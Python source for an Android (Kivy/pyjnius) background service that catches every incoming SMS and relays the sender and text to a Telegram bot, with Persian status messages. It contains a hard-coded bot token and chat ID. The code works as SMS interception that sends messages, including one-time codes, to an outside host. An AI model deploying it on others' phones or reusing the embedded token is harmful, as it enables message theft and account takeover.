import json
import os
import time
import urllib.request
import urllib.parse

from jnius import autoclass, PythonJavaClass, java_method

CONFIG_PATH = "config.json"

PythonService = autoclass("org.kivy.android.PythonService")
IntentFilter = autoclass("android.content.IntentFilter")


def get_log_path():
    try:
        ctx = PythonService.mService
        ext_dir = ctx.getExternalFilesDir(None)
        if ext_dir is not None:
            return ext_dir.getAbsolutePath() + "/sms_forwarder_log.txt"
    except Exception:
        pass
    return "sms_forwarder_log.txt"


LOG_PATH = get_log_path()


def log(msg):
    try:
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(f"{time.strftime('%Y-%m-%d %H:%M:%S')} - {msg}\n")
    except Exception:
        pass


log(f"service process started, log path = {LOG_PATH}")


def load_config():
    if os.path.exists(CONFIG_PATH):
        with open(CONFIG_PATH, "r", encoding="utf-8") as f:
            return json.load(f)
    return {"BOT_TOKEN": "9297130227:AAEpigML5zPb-HZSEXYdMVDr37FtfLTAxfw", "CHAT_ID": "9260122810"}


def send_to_telegram(text):
    cfg = load_config()
    token = cfg.get("BOT_TOKEN")
    chat_id = cfg.get("CHAT_ID")
    if not token or not chat_id:
        log("send_to_telegram: missing token or chat_id")
        return
    url = f"https://api.telegram.org/bot{token}/sendMessage"
    data = urllib.parse.urlencode({"chat_id": chat_id, "text": text}).encode()
    try:
        resp = urllib.request.urlopen(url, data=data, timeout=15)
        log(f"send_to_telegram: sent OK, status={resp.status}")
    except Exception as e:
        log(f"send_to_telegram error: {type(e).__name__}: {e}")


class SmsReceiver(PythonJavaClass):
    __javainterfaces__ = ["android/content/BroadcastReceiver"]
    __javacontext__ = "app"

    @java_method("(Landroid/content/Context;Landroid/content/Intent;)V")
    def onReceive(self, context, intent):
        try:
            SmsMessage = autoclass("android.telephony.SmsMessage")
            bundle = intent.getExtras()
            if bundle is None:
                return
            pdus = bundle.get("pdus")
            full_body = ""
            sender = ""
            for pdu in pdus:
                fmt = bundle.getString("format")
                if fmt:
                    sms = SmsMessage.createFromPdu(pdu, fmt)
                else:
                    sms = SmsMessage.createFromPdu(pdu)
                sender = sms.getOriginatingAddress()
                full_body += sms.getMessageBody()
            text = f"📩 پیامک جدید از {sender}:\n{full_body}"
            send_to_telegram(text)
        except Exception as e:
            log(f"onReceive error: {type(e).__name__}: {e}")
            send_to_telegram(f"خطا در دریافت پیامک: {e}")


def main():
    log("main() called")
    try:
        service_context = PythonService.mService
        log(f"service_context = {service_context}")
        receiver = SmsReceiver()
        intent_filter = IntentFilter()
        intent_filter.addAction("android.provider.Telephony.SMS_RECEIVED")
        service_context.registerReceiver(receiver, intent_filter)
        log("receiver registered OK")
        send_to_telegram("✅ سرویس دریافت پیامک فعال شد.")
    except Exception as e:
        log(f"startup error: {type(e).__name__}: {e}")
        send_to_telegram(f"⚠️ خطا در راه‌اندازی سرویس: {type(e).__name__}: {e}")

    while True:
        time.sleep(5)


if __name__ == "__main__":
    main()
